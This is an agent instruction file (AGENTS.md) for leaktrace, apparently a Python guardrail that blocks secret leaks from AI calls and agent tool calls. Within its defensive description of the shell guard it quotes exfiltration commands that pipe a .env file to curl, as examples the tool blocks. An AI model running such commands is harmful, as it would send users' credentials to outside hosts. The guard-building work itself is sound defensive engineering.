# AGENTS.md — leaktrace v0.1

This file is the project instruction file for Freebuff, Codex, and compatible agents. Read `SPEC.md` before changing anything. `SPEC.md` is the canonical contract; if this file or any comment disagrees with it, follow `SPEC.md` and report the mismatch.

## What this project is

leaktrace is a local-first Stateful AI Guardrail and Leak Forensics tool in Python 3.11+. It has three layers:

1. `leaktrace.guard`: `@trace_guard` fingerprints secrets entering an AI call and blocks outbound leaks. `leaktrace.tool_guard`, `leaktrace.shell_guard`, and `leaktrace.mcp_proxy` add the live agent tool guard for Claude Code hooks and MCP stdio servers; `shell_guard` is the bounded lexical shell side-effect analyzer used by `tool_guard` for shell flows and optional sensitive-read detection. The MCP proxy and Claude post-tool-use hook can opt in with `--mask-results` to mask detected secrets in tool results before the agent sees them. Opt-in `--block-sensitive-reads` gates read-like tools and recognized shell readers of sensitive local files. Opt-in `--monitor` on the Claude pre-tool-use hook and `mcp-guard` records would-be blocks in local counts without stopping the tool call; `leaktrace audit` prints those counts.
2. `leaktrace.indexers`: `.env` files and Claude Code transcripts seed provenance memory.
3. `leaktrace.cli`: Git, CI-range, and log scans add detection and forensic lineage; `agent-hook` and `mcp-guard` expose the live tool guard; `audit` renders local monitor counts.

The provenance memory is SQLite in WAL mode. It stores hashes, masked previews, and origin metadata only. Raw secrets never go to disk, logs, errors, or CLI output.

## Non-negotiable rules

- Never write raw secrets or unmasked secret substrings to SQLite, WAL/SHM files, logs, errors, exit messages, CLI output, docs, or test captures. Use only `sha256`, domain-separated n-gram hashes, and `first4****last4` previews (`****` for 8 characters or fewer). Monitor counts may contain only a sanitized tool name, finding category, domain-separated finding hash, and count.
- Detection is offline by default. The only allowed network call is to a loopback Ollama URL after deterministic secrets are redacted. Never send text to a remote service.
- Use synthetic secrets in tests. Never read the real `~/.claude`, real `.env` files, or real credentials in tests. Isolate `HOME` and config paths with `tmp_path`.
- Never use `shell=True` or interpolate untrusted text into shell commands. Pass Git arguments as lists.
- Never run destructive Git commands, rewrite history, commit, or push unless the user asks. Tests may push only to temporary bare repositories under `tmp_path`.
- Do not add runtime dependencies. Allowed runtime imports: standard library, `typer`, `rich`, `pydantic`, `httpx`. Dev-only: `pytest`, `pytest-asyncio`.
- Do not add commands, flags, or provider integrations that `SPEC.md` does not define. Ask before changing a locked v0.1 decision.

## Implementation status and approach

- Step 1 produced the spec and agent docs. Step 2 hardened `config.py`, `models.py`, `errors.py`, `detector.py`, and `memory_store.py`, and added their tests. Step 3 finished `semantic.py`, both indexers, `forensics.py`, `stream_buffer.py`, and `guard.py`, and added `tests/test_semantic.py`, `tests/test_indexers.py`, `tests/test_forensics.py`, and `tests/test_guard.py`.
- Step 4 added `git_scanner.py`, `cli.py`, `install-hooks`, `LICENSE`, the full `README.md`, and `tests/test_git_scanner.py` and `tests/test_cli.py` (including real temporary Git hook runs). Step 6 (2026-12-27) added the live agent tool guard: `tool_guard.py`, `mcp_proxy.py`, the `agent-hook` and `mcp-guard` commands, and `tests/test_tool_guard.py`. Step 7 hardened live-guard local path tokens, Step 8 (2026-12-27) added opt-in `mcp-guard --mask-results` tool-result masking (`ToolGuard.mask_tool_result` and proxy forwarding), and Step 9 (2026-12-27) added bounded lexical shell side-effect blocking in `ToolGuard.check_tool_call` with safe `SHELL_EXFILTRATION` findings; the analyzer lives in `shell_guard.py`. Step 10 (2026-12-28) added opt-in Claude Code post-tool-use `--mask-results` with shape-preserving `updatedToolOutput` and a static `continue:false` fail-closed stop (including oversized or unreadable stdin), plus opt-in `--block-sensitive-reads` on pre-tool-use hooks and `mcp-guard` with safe `SENSITIVE_FILE_READ` findings and lexical shell read detection. Local path metadata in arguments and results of local-file tools is entropy-exempt, and secret-bearing file-access paths are masked before storage. Step 11 (2026-12-28) adds opt-in `--monitor` to `agent-hook claude pre-tool-use` and `mcp-guard`, local `monitor_counts` rows keyed only by sanitized tool, category, and `forensics.monitor_finding_hash`, and `leaktrace audit`; monitor mode records would-be blocks and lets the call continue, while count-write failures still fail closed with no partial batch counts. All modules in `SPEC.md` Section 4 exist. Implementation and verification status is tracked in `SPEC.md` Section 4; update it there and keep this file aligned. `__init__.py` loads `TraceGuard`, `trace_guard`, and `ToolGuard` lazily; `import leaktrace` and all three exports work.
- Read the relevant existing modules before editing. Preserve public names imported from `leaktrace` unless you update every caller and the spec.
- Follow the dependency order: `models` → `errors` → `config` → `detector`, `memory_store` → `semantic` → `forensics` → `indexers`, `stream_buffer`, `guard` → `shell_guard` → `tool_guard` → `mcp_proxy` → `git_scanner` → `cli`.
- Shared finding assembly, lineage and file-access attachment, semantic-to-finding conversion, and remediation live in `forensics.py`. `guard.py` and `git_scanner.py` call it; `cli.py` only renders findings.
- Update `SPEC.md` first if a contract must change. Keep `AGENTS.md`, `CLAUDE.md`, and `.cursor/rules/leaktrace.mdc` aligned, and update `README.md` when user-facing behavior changes.
- Do not edit `.git/` or `.freebuff/`. Git hooks go into Git's hooks directory only through the `install-hooks` feature or tests in temporary repositories. The live tool guard never edits `.claude/settings.json` or MCP client config automatically.
- Tool-call arguments are outbound and block on deterministic or provenance findings; tool results are inbound and never block. Shell-like command fields also block sensitive-file-to-network shell side effects (for example `cat .env | curl -d @- https://...` and `curl -d @.env https://...`) with a safe `SHELL_EXFILTRATION` finding, without reading files or storing raw values. With `--mask-results` (default off), the MCP proxy observes provenance first when a response matches a remembered tool call, masks detected secrets in server `result` or `error` payloads before forwarding, and fails closed on masking failures or uninspectable server lines (malformed, batch, mixed result/error, or over-depth/over-cap content). The Claude post-tool-use hook uses the same observation-then-masking flow, prints a shape-preserving `hookSpecificOutput.updatedToolOutput` JSON decision only when a value changed, and on any mask-path failure prints a static `continue:false` stop decision instead of exposing the raw result. Opt-in `--block-sensitive-reads` on pre-tool-use hooks and `mcp-guard` blocks read-like tools and recognized shell readers of sensitive local files with safe `SENSITIVE_FILE_READ` findings before they run; it is lexical and does not resolve symlinks or cover arbitrary interpreters. `tool_guard.py`, `shell_guard.py`, and `mcp_proxy.py` never print user-facing text, never call Ollama, and store no raw tool arguments or results; `shell_guard.py` never opens files, resolves symlinks, executes commands, or makes network calls. The live tool guard never edits Claude Code settings or MCP client config automatically. Opt-in `--monitor` on pre-tool-use hooks and `mcp-guard` runs the same checks but records would-be blocks locally by sanitized tool, category, and finding hash, then lets the call continue; clean calls write nothing, counts have no TTL, and a failed count batch fails closed without partial counts. `leaktrace audit` prints width-safe rows with no raw values, previews, arguments, paths, or session IDs.

## Environment and checks

- Python 3.11+ only. The machine's system Python is 3.9.6 and is unsupported. Use `uv`.
- Install or refresh the environment: `uv sync --extra dev`.
- Run all tests: `uv run pytest`.
- Run a focused test while iterating: `uv run pytest tests/test_detector.py -q`.
- CLI sanity check: `uv run leaktrace --help`.
- CI: `.github/workflows/ci.yml` runs `uv sync --locked --extra dev` and `uv run pytest` on Python 3.13 for every push and pull request.
- The milestone is complete only when `uv run pytest` passes completely and the live CLI dry run in `SPEC.md` Section 13 has been run with synthetic secrets.
- Fix failing causes. Never skip, weaken, or delete a test to get a pass. Report exactly which checks ran and which did not.

## Security review checklist for every change

- Does any new path handle a raw secret? Keep it in memory and pass only hashes, masks, or counts onward.
- Could an exception, warning, validation error, subprocess error, or rich traceback echo input text? Remove that path.
- Could a crafted input bypass decode, URL, or n-gram budgets, or cause unbounded recursion or file reads? Add bounds and tests.
- Does a file read skip symlinks and enforce size limits where `SPEC.md` requires it?
- Does any test write test secrets to a captured log or committed fixture? Clean it up.
- Does the change preserve exit codes `0` clean, `1` findings, `2` error, and fail-closed `--strict` behavior?
